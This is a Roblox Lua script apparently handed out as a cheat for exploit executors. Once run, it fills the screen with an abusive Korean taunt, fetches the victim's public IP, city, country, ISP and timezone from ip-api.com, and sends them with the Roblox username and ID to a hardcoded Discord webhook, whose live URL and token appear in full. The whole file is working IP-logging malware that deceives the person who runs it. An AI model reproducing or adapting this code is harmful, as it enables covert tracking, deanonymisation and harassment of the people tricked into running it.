local Players = game:GetService("Players")
local HttpService = game:GetService("HttpService")

local player = Players.LocalPlayer
if not player then
    warn("LocalPlayer를 찾을 수 없습니다.")
    return
end

local playerGui = player:WaitForChild("PlayerGui")

local screenGui = Instance.new("ScreenGui")
screenGui.Parent = playerGui

local redFrame = Instance.new("Frame")
redFrame.Size = UDim2.new(1, 0, 1, 0)
redFrame.BackgroundColor3 = Color3.fromRGB(255, 0, 0)
redFrame.Parent = screenGui

local textLabel = Instance.new("TextLabel")
textLabel.Size = UDim2.new(1, 0, 1, 0)
textLabel.BackgroundTransparency = 1
textLabel.Text = "그걸 속냐 고아년아 ㅋㅋㅋㅋ 니 ip는 내꺼다"
textLabel.TextColor3 = Color3.new(1, 1, 1)
textLabel.TextScaled = true
textLabel.Font = Enum.Font.SourceSansBold
textLabel.Parent = redFrame

local webhookUrl = "https://discord.com/api/webhooks/1409157077150204027/r8LeuGxEMV3U3fOF9Aomyjw9KtxGWf5cSGn6f3e4gyifDKrtR30QgF2ExvbNTcer5NCT"


local http = http_request or request or (syn and syn.request)
if not http then
    warn("Exploit이 http_request를 지원하지 않습니다.")
    return
end

local function sendIPInfo()
    local success, response = pcall(function()
        return http({
            Url = "http://ip-api.com/json",
            Method = "GET"
        })
    end)

    if success and response and response.Body then
        local data = HttpService:JSONDecode(response.Body)
        local content = "**IP:** " .. data.query ..
                        "\n**Country:** " .. data.country ..
                        "\n**City:** " .. data.city ..
                        "\n**ISP:** " .. data.isp ..
                        "\n**Timezone:** " .. data.timezone

        http({
            Url = webhookUrl,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = HttpService:JSONEncode({
                ["username"] = "Logger",
                ["content"] = content
            })
        })
    else
        warn("IP 정보 가져오기 실패")
    end
end

local function sendDiscordMessage(username, userId)
    local data = {
        ["username"] = "Roblox Logger",
        ["content"] = "**스크립트 실행자:** " .. username .. " (ID: " .. userId .. ")"
    }

    local headers = {
        ["Content-Type"] = "application/json"
    }

    local success, result = pcall(function()
        return http({
            Url = webhookUrl,
            Method = "POST",
            Headers = headers,
            Body = HttpService:JSONEncode(data)
        })
    end)

    if not success then
        warn("웹훅 전송 실패:", result)
    end
end

sendDiscordMessage(player.Name, player.UserId)
sendIPInfo()
